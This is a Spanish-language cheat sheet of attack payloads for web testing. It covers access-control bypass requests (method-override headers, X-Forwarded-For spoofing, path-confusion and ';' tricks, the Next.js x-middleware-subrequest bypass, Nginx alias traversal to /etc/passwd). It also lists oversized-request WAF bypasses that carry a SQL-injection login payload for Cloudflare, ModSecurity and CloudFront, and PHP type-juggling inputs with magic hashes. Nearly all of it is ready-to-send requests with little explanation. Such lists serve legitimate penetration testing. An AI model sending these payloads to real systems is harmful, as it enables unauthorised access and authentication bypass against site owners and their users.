# 🦕 ꧁𓊈Access Control Bypass𓊉꧂

**`⃤⃞⃟⃤`** Stack Generico.
```rs
# Usualmente van por POST y el DELETE se puede cambiar por otros metodos.
POST /recurso HTTP/1.1
X-HTTP-Method-Override: DELETE
-----------------------------------
POST /recurso HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_method=DELETE
-----------------------------------
POST /recurso?_method=DELETE HTTP/1.1
------------------------------------
# Headers.
GET /admin HTTP/1.1
X-Forwarded-For: 127.0.0.1
------------------------------------
GET / HTTP/1.1
X-Original-URL: /admin
------------------------------------
# Confusion.
GET /admin%23/../public HTTP/1.1
GET /admin%3f.json HTTP/1.1
GET /login/../dashboard
GET /api/admin/users/ HTTP/1.1 
GET /api/public/../admin/users HTTP/1.1
```
**`⃤⃞⃟⃤`** Nginx + Node/Express.
```rs
GET /admin/ HTTP/1.1
GET /admin%2f HTTP/1.1
GET /public/%2e%2e/admin HTTP/1.1
------------------------------------
# Nginx alias traversal.
GET /static../ HTTP/1.1
GET /static../etc/passwd HTTP/1.1
```
**`⃤⃞⃟⃤`** Apache + PHP.
```rs
# Windows
GET /ADMIN HTTP/1.1
-----------------------------------
# Laravel/Symfony con override.
POST /recurso HTTP/1.1

_method=DELETE
```
**`⃤⃞⃟⃤`** Tomcat / Spring Boot.
```rs
GET /..;/admin HTTP/1.1
GET /admin;jsessionid=abc123 HTTP/1.1
GET /admin/..;/admin HTTP/1.1
GET /public/..;/admin HTTP/1.1
GET /admin/ HTTP/1.1
```
**`⃤⃞⃟⃤`** Django / Flask.
```rs
GET /admin/ HTTP/1.1
```
**`⃤⃞⃟⃤`** Next.js middleware bypass (CVE-2025-29927).
```rs
# Versiones (11.1.4–13.5.6, 14.0–14.2.24, 15.0–15.2.2).
GET /admin HTTP/1.1
x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
```
**`⃤⃞⃟⃤`** IIS / ASP.NET.
```rs
GET /ADMIN HTTP/1.1
GET /admin/ HTTP/1.1
GET /admin\..\secret HTTP/1.1
GET /admin%5c..%5csecret HTTP/1.1
GET /admin. HTTP/1.1
```
## Link Util.
https://github.com/grrrdog/weird_proxies

# 🦕 ꧁𓊈Waf Bypass Oversized Requests𓊉꧂
> Agregar miles de caracteres antes del payload.

**`⃤⃞⃟⃤`** Cloudflare.
```rs
POST / HTTP/1.1
Host: example.com
Content-Length: 8249

foo=8172_Caracteres&username=admin'+OR+1=1--+-&password=admin
```
```rs
python3 -c 'print("A" * 8172)' | wl-copy
```
**`⃤⃞⃟⃤`** ModSecurity.
```rs
POST / HTTP/1.1
Host: example.com
Content-Length: 8249

foo=131072_Caracteres&username=admin'+OR+1=1--+-&password=admin
```
```rs
1. python3 -c 'print("A" * 131072)' | wl-copy
2. python3 -c 'print("A" * 1048576)' | wl-copy
```
**`⃤⃞⃟⃤`** Aws / Cloudfront.
```rs
POST / HTTP/1.1
Host: example.com
Content-Length: 8249

foo=8192_Caracteres&username=admin'+OR+1=1--+-&password=admin
```
```rs
1. python3 -c 'print("A" * 8192)' | wl-copy
2. python3 -c 'print("A" * 16384)' | wl-copy
```
https://www.blackhillsinfosec.com/bypassing-wafs-using-oversized-requests/

# 🦕 ꧁𓊈Type Juggling𓊉꧂
```r
pass[pass]=1
pass[pass][]=1
email=mi_cuenta@ejemplo.com&pass=QNKCDZO  |Magic Hash MD5 240610708 
email=mi_cuenta@ejemplo.com&pass=aaroZmOk |Magic Hash SHA-1 10932435112
email=mi_cuenta@ejemplo.com&pass=TyNOQHUS |Magic Hash SHA-256 34250003024812
pass=0 
id=1abc |Si el ID objetivo es 1, envías 1abc etc.
```
https://hunting.owasp.org/payloads/type-juggling/

https://www.php.net/manual/en/types.comparisons.php

https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/php-tricks-esp/index.html
